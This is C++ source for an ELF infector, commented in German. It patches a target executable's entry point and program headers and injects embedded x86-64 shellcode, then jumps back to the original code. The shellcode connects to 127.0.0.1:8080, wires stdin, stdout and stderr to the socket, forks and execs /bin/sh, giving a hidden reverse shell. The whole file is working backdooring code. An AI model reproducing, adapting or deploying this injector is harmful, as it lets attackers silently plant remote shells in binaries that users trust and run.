#include <elf.h>
#include <fstream>
#include <iostream>
#include <stdio.h>
#include <unistd.h>
#include <stdint.h>
#include <string.h>
#define STACK_SIZE (1 << 20)
#define PAGE_SIZE  4096

using namespace std;


unsigned char shellcode[] = "\x9c\x50\x53\x51\x52\x56\x57\x55\x41\x50\x41\x51\x41\x52\x41\x53\x41\x54\x41\x55\x41\x56\x41\x57\xe9\xdd\x00\x00\x00\x41\x5d\x4d\x8b\x75\x00\x49\xc1\xe6\x08\x4d\x31\xed\x6a\x29\x58\x6a\x02\x5f\x6a\x01\x5e\x48\x31\xd2\x0f\x05\x48\x85\xc0\x49\x89\xc4\x54\x41\x5f\x48\x83\xc4\x08\x6a\x02\x48\x83\xc4\x0a\x68\x1f\x90\x00\x00\x48\x83\xc4\x0a\x68\x7f\x00\x00\x01\x48\x83\xc4\x0e\x6a\x00\x48\x83\xec\x0a\xb8\x2a\x00\x00\x00\x4c\x89\xe7\x48\x89\xe6\xba\x10\x00\x00\x00\x0f\x05\x48\x31\xc0\x4c\x89\xe7\x6a\x00\x5e\x6a\x21\x58\x0f\x05\x48\x31\xc0\x4c\x89\xe7\x6a\x01\x5e\x6a\x21\x58\x0f\x05\x48\x31\xc0\x4c\x89\xe7\x6a\x02\x5e\x6a\x21\x58\x0f\x05\x6a\x39\x58\x0f\x05\x48\x83\xf8\x00\x75\x1e\x41\x56\x48\xff\xc4\x80\x74\x24\x07\x02\x49\x89\xe5\x48\x31\xc0\x6a\x00\x6a\x00\x5e\x5a\x6a\x3b\x58\x4c\x89\xef\x0f\x05\x48\x31\xc0\x4d\x31\xed\x48\x31\xff\x48\x31\xd2\x48\x31\xf6\x4d\x31\xf6\x41\x57\x5c\x41\x5f\x41\x5e\x41\x5d\x41\x5c\x41\x5b\x41\x5a\x41\x59\x41\x58\x5d\x5f\x5e\x5a\x59\x5b\x58\x9d\xe9\x91\x91\x91\x91\xe8\x1e\xff\xff\xff\x2f\x62\x69\x6e\x2f\x73\x68";

int main(int argc, char * argv[]) {
       /*
	*
	*   Berechne den relativen Offset für die Rücksprungadresse und schreibe
	*   es in den Shellcode-Speicher rein.
	*
	* */ 
       	int offset_q;
	for(int i = 0; i<262; i++)
	{
		if(shellcode[i] ==  0x91)
                {

			offset_q = i - 1;
			break;
		} 
	}
	uint32_t entry_address = 0x1cf91;
	uint32_t  offset_shellcode = offset_q;
	uint32_t temp;
	unsigned int precEntry = 0x5620;
    temp = (entry_address + offset_shellcode + 5);
    temp = temp - precEntry;
	temp = ~temp;
	temp = temp + 1;
        memcpy(&shellcode[offset_q + 1], &temp, sizeof(temp));
	printf("x86 OFFSSET: %x\n", temp);
    std::fstream file(argv[1],
                      std::ios::in | std::ios::out | std::ios::binary);
    if (!file) {
        std::cerr << "Failed to open file\n";
        return 1;
    }

    // Read ELF header
    /*
     *  Schreibe die neue Einsprungsadresse  in den ELF-Header
     */

    Elf64_Ehdr ehdr;
    file.read(reinterpret_cast<char*>(&ehdr), sizeof(ehdr));
	ehdr.e_entry = 0x1cf91;
	file.seekp(0);
 file.write(reinterpret_cast<char*>(&ehdr), sizeof(ehdr));
    // Verify ELF magic
    if (ehdr.e_ident[EI_MAG0] != ELFMAG0 ||
        ehdr.e_ident[EI_MAG1] != ELFMAG1 ||
        ehdr.e_ident[EI_MAG2] != ELFMAG2 ||
        ehdr.e_ident[EI_MAG3] != ELFMAG3) {
        std::cerr << "Not an ELF file\n";
        return 1;
    }
   /**
     *  Vergrößere den Programm-Header
     */
    Elf64_Phdr  phdr[ehdr.e_phnum];
    file.seekp(ehdr.e_phoff + 2 * sizeof(Elf64_Phdr));
    file.read(reinterpret_cast<char*>(&phdr[0]), sizeof(phdr[0]));
//     printf(" %x %x %x\n", phdr[0].p_offset, phdr[0].p_vaddr, phdr[0].p_paddr);
//	phdr[7].p_align  = 0x1000;
  	
    phdr[0].p_type = PT_LOAD;
	phdr[0].p_offset =  0x3000;
	phdr[0].p_vaddr  =  0x3000;
	phdr[0].p_paddr  =  0x3000;
	phdr[0].p_filesz = 0x1afff;
	phdr[0].p_memsz  = 0x1afff; 
	phdr[0].p_flags  = PF_R | PF_X;
	phdr[0].p_align  = 0x1000;  
	file.write(reinterpret_cast<char*>(&phdr[0]), sizeof(phdr[0])); 

	/*
	 *  Verschiebe den nächsten Programm-Header
	 */
	 
    file.seekp(ehdr.e_phoff + 3 * sizeof(Elf64_Phdr));
    file.read(reinterpret_cast<char*>(&phdr[0]), sizeof(phdr[0]));
    phdr[0].p_type = PT_LOAD;
	phdr[0].p_offset =  0x1e061;
	phdr[0].p_vaddr  =  0x1e061;
	phdr[0].p_paddr  =  0x1e061;
	phdr[0].p_filesz = 0x8e40;
	phdr[0].p_memsz  = 0x8e40; 
	phdr[0].p_flags  = PF_R;
	phdr[0].p_align  = 0x1000;  
	file.write(reinterpret_cast<char*>(&phdr[0]), sizeof(phdr[0]));
    file.seekp(0x1cf81 + 16);
    file.write(reinterpret_cast<char*>(shellcode), sizeof(shellcode));
    /*
     *        Vergrößere den Text-Segment um 277 Bytes
     *      
     *        Vorherige Startadresse vom Text-Segment  0x1a86ee
     *        Neue      Startadresse vom Text-Segment  0x1a87c2 + 0x41
     * */
/*
	file.seekp(ehdr.e_shoff);
	Elf64_Shdr shdr[ehdr.e_shnum];
	file.read(reinterpret_cast<char*>(shdr), sizeof(shdr));

	shdr[5].sh_type = SHT_PROGBITS;
	shdr[5].sh_addr = 0x401100;
	shdr[5].sh_offset = 0x1100;
	shdr[5].sh_size  = 0x1a87c2 + 0x41;
	shdr[5].sh_addralign =16 ;
	shdr[5].sh_flags  = SHF_ALLOC | SHF_EXECINSTR;
	file.seekp(ehdr.e_shoff + 5 * sizeof(Elf64_Shdr));
	file.write(reinterpret_cast<char*>(&shdr[5]), sizeof(shdr[5]));
	printf("JUST WRITTEN\n");
        file.seekp(0x1a97fd);
        file.write(reinterpret_cast<char*>(shellcode), sizeof(shellcode)); */
	file.close();   	
	return 0;
}








